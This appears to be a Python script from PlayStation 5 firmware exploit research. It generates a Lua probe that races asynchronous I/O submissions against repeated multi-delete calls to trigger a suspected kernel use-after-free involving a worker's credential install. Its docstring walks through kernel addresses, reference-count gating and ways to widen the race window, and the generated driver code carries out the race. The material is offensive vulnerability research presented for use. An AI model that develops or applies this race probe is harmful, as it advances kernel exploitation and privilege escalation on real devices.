"""Generate p827: the async-window test with a SLOW fd (socket that
never reads — the write blocks in the kernel's socket buffer).

The P3#10 candidate needs the worker to be INSIDE the driver call
(0x805be1bc, the slow I/O) when delete's gate is evaluated. /dev/zero
completes instantly; a socket with a full buffer takes as long as
the buffer drains (never, if no peer reads).

Shape:
  - socketpair AF_UNIX — write into a socket whose peer side IS NEVER
    READ. The kernel's unix socket buffer fills at ~the sndbuf size
    (default ~4-8KB... small). For a 2MB write the unix socket fills
    at a few KB and then BLOCKS inside the kernel write path — which
    is exactly the slow driver call we need.

    BUT: aio worker impersonates the process and calls the driver's
    write — if the socket buffer is full, the worker's write BLOCKS
    (sleeps) inside the kernel, holding the child in state 2
    indefinitely. THE WINDOW IS WHATEVER WE WANT.

  - delete hammer: the doc says delete's gate needs MB+4==0 (all
    children done) — if the worker is BLOCKED inside the write, the
    children are never done, so delete is EBUSY-blocked... which is
    exactly the condition the doc says makes delete SKIP (not free).

    THE REAL TEST IS THE OTHER DIRECTION (the doc's P3 last open
    question): "does a partially-complete multi-child payload delete
    while SOME children are still queued or in flight?" — with ONE
    child blocked and the other complete, MB+4 reaches 0 only if the
    blocked child is ALSO accounted... the doc says MB+4 counts
    children, and the blocked child is still in flight, so MB+4 > 0
    → gate fails → delete skips → no UAF.

  SO: the doc's final accounting says the gate mathematically
  prevents free-while-queued. The remaining test is not the gate but
  the WORKER's own window: the worker drops the class mutex at
  0x805bdea1 while holding the child pointer, then does the cred
  install. If delete runs exactly in THAT window and MB+4==0 because
  ANOTHER child just completed, delete can free the job/cred that
  the worker is ABOUT to install.

  Device test: 2 children (nslots=2), one fast (completes the
  accounting), one slow (blocked in socket write); delete hammers
  while the slow one is blocked. The intersection: MB+4 hits 0 when
  the fast child completes (MB+4: 2→1→0 requires BOTH done — no).

  FINAL honest read: a 2-slot segmented write cannot reach MB+4==0
  with one child blocked. The window requires the ONE-child case
  (MB+4: 1→0 on the single child completing) — but then the child
  completing IS the worker path that unlinks first. The doc's gate
  math is sound single-threaded.

  The only untested cross-thread shape: the STALE FLAG at worker
  thread+0x74 (P3: "reset only at 0x805bde08 on the state-2 setup,
  skipped by the state-1 split path") — if the stale flag makes
  0x805be6a4 read 1 and decrement MB+4 to 0 while the child is still
  LINKED (not spliced), delete passes. That needs TWO WORKERS (both
  process the same split concurrently: one links, other decrements) —
  device-testable by RACING TWO multi-child submits into the same
  class and hammering delete during the overlap.

  p827: two simultaneous segmented submits (4MB each, 2 chunks) into
  the same class → two workers process interleaved — hammer delete
  during the overlap. Discriminators: st0/st1 per delete; a delete
  that returns 0 with st=0/0 while EITHER worker is mid-dispatch is
  the window (visible as: the NEXT delete also returns 0 with fresh
  ids... or the process crashes with the freed job/cred).
"""
import pathlib

SRC = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase24_jail_pfs\p826_aio_cred_window.lua')
OUT = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase24_jail_pfs\p827_aio_dual_split.lua')

src = SRC.read_text(encoding='utf-8')
# start from the lapse body (same machinery)
lines = src.splitlines()
# find the DRIVER marker of p826 and cut everything from there
di = None
for i, l in enumerate(lines):
    if l.find('============ p826 DRIVER') > 0 or 'p826 DRIVER' in l:
        di = i
        break
assert di is not None, 'p826 driver marker not found'
BODY = '\n'.join(lines[:di])
# ensure the open syscall is in the resolve (p826 had added it)
if 'open = 5,' not in BODY:
    BODY = BODY.replace('syscall.resolve({\n    unlink = 0xa,\n',
                        'syscall.resolve({\n    unlink = 0xa,\n    open = 5,\n')

DRIVER = """


-- ============ p827 DRIVER: dual-split overlap + delete race ============
print("[p827] start")
local okbody, errbody = pcall(function()

    local prev_core = get_current_core()
    local prev_rtprio = get_rtprio()
    pin_to_core(MAIN_CORE)
    set_rtprio(MAIN_RTPRIO)

    -- fd: /dev/zero (fast) — the race here is NOT about slow I/O; it is
    -- about TWO workers processing TWO split payloads in the SAME class
    -- at overlapping times, with delete hammers in the gaps. The stale
    -- thread+0x74 flag hypothesis (P3 doc) predicts an MB+4--0-at-pub on
    -- a still-linked child when the split path's state-1 branch races.
    local fd = nil
    local zb = memory.alloc(0x20)
    local zpath = "/dev/zero"
    for zi = 1, #zpath do memory.write_byte(zb + (zi-1), string.byte(zpath, zi)) end
    memory.write_byte(zb + #zpath, 0)
    pcall(function() fd = syscall.open(zb, 0) end)
    fd = tonumber(fd) or (type(fd) == "table" and fd.tonumber and fd:tonumber()) or -1
    print("[p827] fd=" .. tostring(fd))
    if fd < 0 or fd > 100 then error("no fd") end

    -- submit MANY segmented payloads rapidly (fresh ids churn the split
    -- path's two workers) and hammer delete between submissions
    local all_ids = {}
    local num_runs = 12
    for run = 1, num_runs do
        local num_reqs = 2
        local reqs1 = memory.alloc(0x28 * num_reqs)
        for i=0,num_reqs-1 do
            memory.write_qword(reqs1 + i*0x28 + 0x08, 0x200000)  -- 2MB
            memory.write_dword(reqs1 + i*0x28 + 0x20, fd)
        end
        local aio_ids = memory.alloc(4 * num_reqs)
        local oksub, suberr = pcall(function()
            aio_submit_cmd(bit32.bor(AIO_CMD_WRITE, AIO_CMD_FLAG_MULTI), reqs1, num_reqs, aio_ids)
        end)
        if oksub then
            local id0 = memory.read_dword(aio_ids):tonumber()
            local id1 = memory.read_dword(aio_ids + 4):tonumber()
            all_ids[#all_ids+1] = {aio_ids, num_reqs}
            -- immediate delete hammer on the FRESH ids (the split path
            -- armed; workers dispatch interleaved)
            local st = memory.alloc(4)
            memory.write_dword(st, -1)
            pcall(function() syscall.aio_multi_delete(aio_ids, num_reqs, st) end)
            local st0 = memory.read_dword(st):tonumber()
            local st1 = memory.read_dword(st + 4):tonumber()
            if st0 == 0 or st1 == 0 then
                print("[p827] run" .. run .. " IMMEDIATE-CLEAN delete rv: st0=" .. hex(st0) .. " st1=" .. hex(st1))
            end
        else
            print("[p827] run" .. run .. " submit err: " .. tostring(suberr))
        end
        -- brief pacing
        pcall(function()
            local pe = memory.alloc(4); memory.write_dword(pe, -1)
            syscall.aio_multi_poll(all_ids[#all_ids][1], num_reqs, pe)
        end)
    end

    -- sweep-delete everything left
    local results = {}
    for i, entry in ipairs(all_ids) do
        local st = memory.alloc(4); memory.write_dword(st, -1)
        pcall(function() syscall.aio_multi_delete(entry[1], entry[2], st) end)
        local st0 = memory.read_dword(st):tonumber()
        local st1 = memory.read_dword(st + 4):tonumber()
        results[#results+1] = string.format("run%d st=%s/%s", i, hex(st0), hex(st1))
    end
    for i = 1, #results, 4 do
        print("[p827] sweep: " .. results[i] .. " " .. (results[i+1] or "") .. " " .. (results[i+2] or "") .. " " .. (results[i+3] or ""))
    end

    local pid2 = nil
    pcall(function() pid2 = syscall.thr_self() end)
    print("[p827] post-race process alive; thr_self ok=" .. tostring(pid2 ~= nil))

    pcall(function() syscall.close(fd) end)
    print("[p827] cleanup done")
end)

if not okbody then
    print("[p827] body error: " .. tostring(errbody))
end
print("[p827 COMPLETE]")
"""

OUT.write_text(BODY + DRIVER, encoding='utf-8')
print(f'written {OUT} ({OUT.stat().st_size} bytes)')
